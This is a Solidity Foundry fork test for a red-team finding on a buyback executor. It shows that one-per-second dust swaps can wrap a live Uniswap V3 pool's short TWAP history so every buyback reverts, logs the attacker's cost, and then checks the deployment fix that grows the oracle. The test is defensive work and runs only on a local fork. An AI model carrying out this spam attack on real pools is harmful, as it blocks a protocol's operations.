// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {Test} from "forge-std/Test.sol";
import {BuybackExecutor} from "../../../../src/economics/BuybackExecutor.sol";
import {BuybackReserve} from "../../../../src/economics/BuybackReserve.sol";
import {V3TwapOracle} from "../../../../src/economics/lib/V3TwapOracle.sol";
import {IUniswapV3PoolLike} from "../../../../src/economics/interfaces/IUniswapV3PoolLike.sol";
import {BuybackScriptHarness} from "../../../fork/EconomicsGoLiveFork.t.sol";
import {ForkBlocks} from "../../../utils/ForkBlocks.sol";

interface IERC20R6 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function deposit() external payable;
}

interface ISwapRouter02R6 {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

/// The executor's oracle read, standalone (so the attack can be shown on the live pool before anything is deployed).
contract TwapProbe {
    function meanTick(address pool, uint32 window) external view returns (int24) {
        return V3TwapOracle.meanTick(IUniswapV3PoolLike(pool), window);
    }
}

/// RT6-E-01 on a fork of Robinhood Chain 4663 (the real $LOCK / WETH pool; nothing leaves the local EVM).
/// Opt-in: OMEGA_FORK=1 [OMEGA_FORK_RPC=...] forge test --match-contract RT6EconomicsFork -vv
contract RT6EconomicsForkTest is Test {
    address internal constant LOCK = 0xd5BF43f29BF7Aa5bb42Ae9e217b84B86EB7a4B94;
    address internal constant LOCK_POOL = 0x4562cA679DcCc38f2dd59d28B2eBFEC99f507AF2;
    address internal constant WETH = 0x0Bd7D308f8E1639FAb988df18A8011f41EAcAD73;
    address internal constant SWAP_ROUTER02 = 0xCaf681a66D020601342297493863E78C959E5cb2;
    BuybackReserve internal constant RESERVE = BuybackReserve(payable(0x4B0DDB35Fd1C1b4c9Aca3F2892bDbFCa886078EB));
    address internal constant FOUNDER = 0xE5f3eDA348f1B7e75242C7232083307cA81Ac12c;
    uint32 internal constant WINDOW = 1800;

    bool internal forked;
    TwapProbe internal probe;

    modifier onlyFork() {
        if (!forked) {
            vm.skip(true);
            return;
        }
        _;
    }

    function setUp() public {
        if (!vm.envOr("OMEGA_FORK", false)) return;
        ForkBlocks.select(vm.envOr("OMEGA_FORK_RPC", string("rh_mainnet")), 4663);
        require(block.chainid == 4663, "not 4663");
        forked = true;
        probe = new TwapProbe();
        vm.deal(address(this), 10 ether);
        IERC20R6(WETH).deposit{value: 5 ether}();
        IERC20R6(WETH).approve(SWAP_ROUTER02, type(uint256).max);
        IERC20R6(LOCK).approve(SWAP_ROUTER02, type(uint256).max);
    }

    function _swap(address tokenIn, address tokenOut, uint256 amountIn) internal returns (uint256) {
        return ISwapRouter02R6(SWAP_ROUTER02).exactInputSingle(
            ISwapRouter02R6.ExactInputSingleParams(tokenIn, tokenOut, 10_000, address(this), amountIn, 0, 0)
        );
    }

    /// One dust round trip per second: each leg moves the tick, so each second writes one observation.
    function _spam(uint256 seconds_) internal returns (uint256 spentWeth) {
        uint256 w0 = IERC20R6(WETH).balanceOf(address(this));
        uint256 got;
        for (uint256 i = 0; i < seconds_; ++i) {
            vm.warp(block.timestamp + 1);
            vm.roll(block.number + 10);
            if (i % 2 == 0) got = _swap(WETH, LOCK, 0.002 ether);
            else _swap(LOCK, WETH, got);
        }
        spentWeth = w0 - IERC20R6(WETH).balanceOf(address(this));
    }

    function _cardinality() internal view returns (uint16 card, uint16 next) {
        (,,, card, next,,) = IUniswapV3PoolLike(LOCK_POOL).slot0();
    }

    function test_E01_livePool_historyWrappedByDustSwaps() public onlyFork {
        (uint16 card, uint16 next) = _cardinality();
        if (next > WINDOW) {
            vm.skip(true); // already grown on chain: nothing to show
            return;
        }
        assertLt(card, WINDOW, "fewer slots than the TWAP window (seconds)");
        probe.meanTick(LOCK_POOL, WINDOW); // readable today (history > 30 days)
        uint256 cost = _spam(card);
        emit log_named_uint("attacker cost in WETH (fees, wei)", cost);
        vm.expectRevert();
        probe.meanTick(LOCK_POOL, WINDOW); // ObservationHistoryTooShort: every buyback reverts
    }

    function test_E01_fixed_deployScriptGrowsTheOracle() public onlyFork {
        if (RESERVE.executor() != address(0)) {
            vm.skip(true);
            return;
        }
        string memory dir = string.concat("deployments/.fork-rt6-", vm.toString(block.number));
        vm.createDir(dir, true);
        string memory cfgPath = string.concat(dir, "/economics.config.json");
        vm.writeFile(cfgPath, vm.readFile("deploy/economics.config.json"));
        vm.writeJson(string.concat("\"", dir, "/economics.json\""), cfgPath, ".output");
        vm.setEnv("OMEGA_DEPLOY_CONFIG", cfgPath);
        vm.setEnv("OMEGA_CORE_DEPLOYMENT", "deployments/4663/omega.json");
        vm.deal(FOUNDER, 1 ether);
        BuybackScriptHarness s = new BuybackScriptHarness();
        (, address adapter, address x) = s.runInTest();
        vm.removeDir(dir, true);

        (, uint16 next) = _cardinality();
        assertGe(next, WINDOW + 120, "plan grew the $LOCK pool oracle");
        _spam(WINDOW + 200); // longer than the whole grown ring
        probe.meanTick(LOCK_POOL, WINDOW); // still readable
        (uint256 twapOut,) = BuybackExecutor(payable(x)).twapFloor(adapter, WETH, 0.05 ether);
        assertGt(twapOut, 0, "the executor's floor survives the same spam");
    }
}
